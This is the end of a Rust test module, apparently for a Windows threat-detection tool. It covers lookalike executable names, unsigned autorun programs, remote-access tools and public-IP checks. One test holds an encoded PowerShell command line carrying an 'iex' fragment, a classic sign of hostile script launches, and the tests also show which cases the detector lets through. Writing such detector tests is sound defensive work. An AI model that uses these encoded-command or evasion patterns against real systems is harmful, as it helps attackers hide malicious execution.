        s = with_proc(s, 9, r"C:\Windows\explorer.exe", trusted("Microsoft Windows"));
        assert!(eval(&s).is_empty());
    }

    #[test]
    fn ordinary_names_are_not_lookalikes() {
        for n in ["service.exe", "iexplore.exe", "server.exe", "explorer++.exe", "class.exe"] {
            let s = with_proc(snap(), 1, &format!(r"C:\Users\a\{n}"), Signature::Unsigned);
            assert_eq!(level(&s), None, "{n}");
        }
    }

    #[test]
    fn unsigned_game_in_other_folder_is_quiet() {
        let p = r"D:\Oyunlar\oyun.exe";
        let s = run_key(online(with_proc(snap(), 1, p, Signature::Unsigned), 1, 7707), p);
        assert!(eval(&s).is_empty());
    }

    #[test]
    fn developer_powershell_is_quiet() {
        let mut s = with_proc(
            snap(),
            1,
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            trusted("Microsoft Windows"),
        );
        s.procs[0].cmdline = Some("powershell.exe -NoProfile -EncodedCommand aQBlAHgA".into());
        assert!(eval(&s).is_empty());
    }

    #[test]
    fn ordinary_windows_autorun_is_quiet() {
        let s = run_key(snap(), r"C:\Windows\System32\SecurityHealthSystray.exe");
        assert!(eval(&s).is_empty());
        assert!(eval(&run_key(snap(), "")).is_empty());
    }

    #[test]
    fn missing_signature_info_does_not_accuse() {
        let mut s = online(with_proc(snap(), 1, APP, Signature::Unknown), 1, 4782);
        s = run_key(s, APP);
        assert!(eval(&s).is_empty());
    }

    #[test]
    fn remote_tool_is_a_notice() {
        let p = r"C:\Program Files (x86)\AnyDesk\AnyDesk.exe";
        let s = online(with_proc(snap(), 1, p, trusted("AnyDesk Software GmbH")), 1, 443);
        let f = &eval(&s)[0];
        assert_eq!(f.level, Level::Notice);
        assert!(matches!(&f.reasons[0], Reason::RemoteTool { connected: true, .. }));
    }

    #[test]
    fn private_addresses_are_not_public() {
        for ip in ["10.0.0.1", "192.168.1.1", "127.0.0.1", "100.64.0.1", "::1", "fe80::1", "fd00::1", "::ffff:10.0.0.1"]
        {
            assert!(!is_public(&ip.parse().unwrap()), "{ip}");
        }
        assert!(is_public(&"8.8.8.8".parse().unwrap()));
        assert!(is_public(&"2606:4700::1111".parse().unwrap()));
    }
}
